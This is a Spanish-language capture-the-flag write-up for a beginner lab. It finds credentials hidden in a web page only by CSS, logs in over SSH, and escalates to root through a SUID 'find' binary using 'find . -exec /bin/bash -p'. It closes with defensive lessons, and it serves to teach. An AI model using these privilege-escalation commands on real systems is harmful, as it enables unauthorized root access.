# CTF Writeups — Rodrigo-hckr

## Información general
| Campo | Detalle |
|-------|---------|
| **Plataforma** | whoami-labs.com |
| **Laboratorio** | SUID |
| **Dificultad** | Fácil |
| **OS** | Linux (Ubuntu) |
| **Técnicas** | Information Disclosure, SUID Privilege Escalation |

---

## Reconocimiento

### Despliegue del laboratorio
```bash
sudo bash startlab.sh
# IP desplegada: 172.17.0.2
```

### Escaneo de puertos
```bash
nmap -sV -Pn 172.17.0.2
```
**Resultado:**
- Puerto **22** — OpenSSH 8.9p1
- Puerto **8080** — Apache httpd 2.4.52

---

## Information Disclosure

Al analizar el código fuente de `http://172.17.0.2:8080` con `curl`, se encontraron credenciales ocultas visualmente mediante CSS (`color:#0a0a0f` sobre fondo `#0a0a0f`):
```bash
curl http://172.17.0.2:8080
```

**Credenciales encontradas:**
- Usuario: `student`
- Contraseña: `skylar/99`

> ⚠️ Técnica: **Security through obscurity** — ocultar datos sensibles solo con CSS es una mala práctica. El contenido sigue siendo texto plano en el HTML.

---

## Acceso inicial
```bash
ssh student@172.17.0.2
# password: skylar/99
```

---

## Escalada de privilegios — SUID

Búsqueda de binarios con bit SUID activo:
```bash
find / -perm -4000 -type f 2>/dev/null
```

**Binarios vulnerables encontrados:**
- `/usr/bin/find`
- `/usr/bin/cp`
- `/usr/bin/mv`

### Explotación con `find`
```bash
find . -exec /bin/bash -p \; -quit
whoami
# root
```

---

## Flag
```bash
cat /root/flag.txt
# RDp_Exi7
```

---

## Lecciones aprendidas

- Nunca ocultar credenciales en HTML con CSS — son visibles en el código fuente
- Auditar binarios SUID regularmente con `find / -perm -4000`
- Binarios como `find`, `cp` y `mv` con SUID son vectores críticos de escalada
- Referencia: [GTFOBins — find](https://gtfobins.github.io/gtfobins/find/)
